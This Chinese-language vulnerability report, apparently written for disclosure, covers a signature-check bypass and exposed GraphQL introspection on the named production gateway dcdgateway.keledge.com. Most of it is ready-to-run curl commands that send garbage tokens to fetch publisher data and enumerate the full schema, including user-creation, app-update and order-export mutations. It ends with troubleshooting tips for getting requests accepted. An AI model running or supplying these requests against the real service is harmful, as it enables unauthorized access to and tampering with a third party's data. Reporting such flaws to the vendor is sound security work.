# keledge DCD GraphQL 网关签名校验完全失效：token 任意值均通过，仅 Nonce 防重放；introspection 全量 schema 暴露

## 前置条件
- 无需任何账号/密钥/有效 token（token 传任意垃圾值均 Success:true）
- 目标端点：https://dcdgateway.keledge.com/transfer/dcd/php/graphql
- Content-Type: application/x-www-form-urlencoded

## 复现

### 1) token 传垃圾值仍返回业务数据（签名校验失效）
```bash
curl -s "https://dcdgateway.keledge.com/transfer/dcd/php/graphql" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'operationName=publisherList' \
  --data-urlencode 'query=query publisherList{publisherList{Publisher}}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'BridgePlatformName=aqrcloud_web' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'apiversion=1.0' \
  --data-urlencode 'platform=web' \
  --data-urlencode 'Nonce=<任意未用过的uuid>' \
  --data-urlencode 'timestamp=2026-11-11 18:00:00' \
  --data-urlencode 'token=garbage_token_0000'
```
响应：
```
HTTP 200
{"Success":true,"Code":200,"Data":{"publisherList":[{"Publisher":"中国法制出版社"},...]}}
```
对照：同一请求发 phei.keledge.com:50002 token=garbage → {"Success":false,"Code":11,"Description":"api接口签名错误"}，证明 dcdgateway 签名未校验。

### 2) introspection 未禁用，完整 schema 可枚举
```bash
curl -s "https://dcdgateway.keledge.com/transfer/dcd/php/graphql" \
  --data-urlencode 'operationName=IntrospectionQuery' \
  --data-urlencode 'query=query{__schema{types{name fields{name}}}}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'BridgePlatformName=aqrcloud_web' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'apiversion=1.0' \
  --data-urlencode 'platform=web' \
  --data-urlencode 'Nonce=<新uuid>' \
  --data-urlencode 'timestamp=<当前>' \
  --data-urlencode 'token=x'
```
响应：
```
HTTP 200
{"Success":true,"Data":{"__schema":{"types":[...73个type...]}}}
```
Mutation 含 59 字段（createContent/updateContent/createUserInfo/updateApp/exportOrderList 等）、Query 含 52 字段（aqrList/orderList/userInfoList/generateToken 等）。

## 判据
- token 传任意垃圾值 → Success:true 且返回真实业务数据（签名失效）
- 仅 Nonce 防重放生效：重放同一 Nonce → Code 13
- introspection 返回完整 __schema（73 types），可枚举全部变更/查询接口

## 失败常见原因
- Nonce 重复 → Code 13，需每次换新 Nonce
- Content-Type 必须 application/x-www-form-urlencoded（JSON 可能不被接受）